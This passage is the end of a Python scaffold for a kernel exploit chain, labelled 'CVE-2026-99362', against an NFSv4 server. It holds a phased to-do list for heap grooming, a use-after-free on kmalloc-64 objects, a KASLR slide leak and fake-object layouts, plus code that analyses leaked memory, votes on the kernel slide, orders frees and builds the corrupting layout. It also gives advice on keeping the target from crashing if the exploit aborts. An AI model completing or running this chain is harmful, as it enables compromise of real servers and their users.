    "Phase 1: pick the successor whose leaked page still shows 1-4 slot "
    "records, arm it, replay with replay_seqids() and store the 4096 blob.",
    "Phase 2: vote_window_base() over the blob; if None, arm another successor "
    "and re-leak (never free without a base).",
    "Phase 2: derive the KASLR slide from vote_slide(blob) (ANCHORS).  The "
    "conn page has no core-text pointer; this is the open problem.",
    "Phase 2: prepare N vehicle sessions (42 slots, 0-gid prime, own client, "
    "same C0) BEFORE freeing anything: their alloc_conn is kmalloc-64 too.",
    "Phase 2: build the page: kfree(G0) through a vehicle, then EXCHANGE_ID + "
    "CREATE_SESSION(1 slot) on a fresh socket X with a FRESH client name.",
    "Phase 3: build the ONE compound [SEQUENCE(C0,ct=0) DESTROY(vehicle) "
    "OPEN(layout_A) OPEN(layout_S) OPEN(layout_T)] and send it on C0.",
    "Phase 3: re-leak, repair_plan(), execute each kfree+OPEN with a spare "
    "vehicle; refuse any position that is still a conn/group_info.",
    "Phase 4: assert_trigger_ready(), then shutdown(fd_X, SHUT_WR) + close; "
    "poll the proof file over NFS (LOOKUP+READ on C0) for up to 30 s.",
    "Abort path: after the first kfree of A, exiting closes fd X and triggers "
    "call_xpt_users on a freed chunk; park fd X in a keeper child (sleep) or "
    "loop repairs, never exit with the fd still owned by the caller.",
    "Measure and replace every constant tagged [MEASURE] in SPEC2.md.",
]


def dry_run(path, base=None, slide=None):
    blob = open(path, "rb").read()
    an = analyse_window(blob, base)
    print("window base   : %s" % a64(an["base"]))
    print("page boundary : %s" % (None if an["boundary"] is None else hex(an["boundary"])))
    print("slots seen    : %d %s" % (len(an["slots"]),
                                    [(s["idx"], hex(s["o"])) for s in an["slots"]]))
    print("conns         : %d" % len(an["conns"]))
    if an["base"] is None:
        print("no base vote: re-leak (do not free anything)")
        return 2
    tgt, why = find_target(blob, an["base"])
    if not tgt:
        print("no target: %s" % "; ".join(why[:6]))
        return 1
    print("A=%s S=%s T=%s" % (a64(tgt["A"]), a64(tgt["S"]), a64(tgt["T"])))
    print("free order: %s" % [(f["name"], a64(f["addr"]), f["dst_idx"])
                              for f in plan_frees({"A": tgt["A"], "S": tgt["S"],
                                                   "T": tgt["T"]})])
    if slide is None:
        slide, n = vote_slide(blob)
        print("slide vote    : %s (%d hits)" % (a64(slide), n))
    if slide is not None:
        links = dict(pers=tgt["conn"]["pers"], persp=tgt["conn"]["persp"],
                     nx=tgt["conn"]["nx"], pr=tgt["conn"]["pr"])
        print("layout_A      : %s" % build_layout_A(links, tgt["conn"]["xp"],
                                                     tgt["conn"]["ses"], slide=slide).hex())
    return 0


def vote_slide(blob):
    votes = {}
    for o in range(0, len(blob) - 8):
        q = q64(blob, o)
        if not (KTEXT <= q < KTEXT + KBASE_RANGE):
            continue
        for a in ANCHORS:
            sl = q - KTEXT - a
            if 0 <= sl < KBASE_RANGE and sl % KSTEP == 0:
                votes[sl] = votes.get(sl, 0) + 1
    if not votes:
        return None, 0
    sl, n = max(votes.items(), key=lambda kv: kv[1])
    return (sl if n >= 2 else None), n


def mark_order(perm, nslots=SLOTS_PER_PAGE):
    """Writers in descending address order, as far as `perm` (w -> Succ)
    determines it: a writer whose successor is already known is placed before
    the unknown ones; unconstrained slots keep index order (measured 31/42
    vs 27/42 discoveries)."""
    pred = {k: w for w, k in perm.items() if k is not None}
    chain, cur = [], None
    for k in pred:
        if k not in pred.values():
            cur = k
            break
    seen = set()
    while cur is not None and cur not in seen:
        seen.add(cur)
        chain.append(cur)
        cur = pred.get(cur)
    known = list(reversed(chain))                    # highest address first
    rest = [w for w in range(nslots) if w not in known]
    return known + rest


def main(argv=None):
    ap = argparse.ArgumentParser(description="CVE-2026-99362 final chain scaffold")
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--todo", action="store_true")
    ap.add_argument("--dry-run", metavar="BLOB")
    ap.add_argument("--base", type=lambda x: int(x, 0))
    ap.add_argument("--slide", type=lambda x: int(x, 0))
    a = ap.parse_args(argv)
    if a.selftest:
        return selftest()
    if a.todo:
        for i, t in enumerate(WIRING_TODO, 1):
            print("%2d. %s" % (i, t))
        return 0
    if a.dry_run:
        return dry_run(a.dry_run, a.base, a.slide)
    print(__doc__.strip())
    return 2


if __name__ == "__main__":
    sys.exit(main())
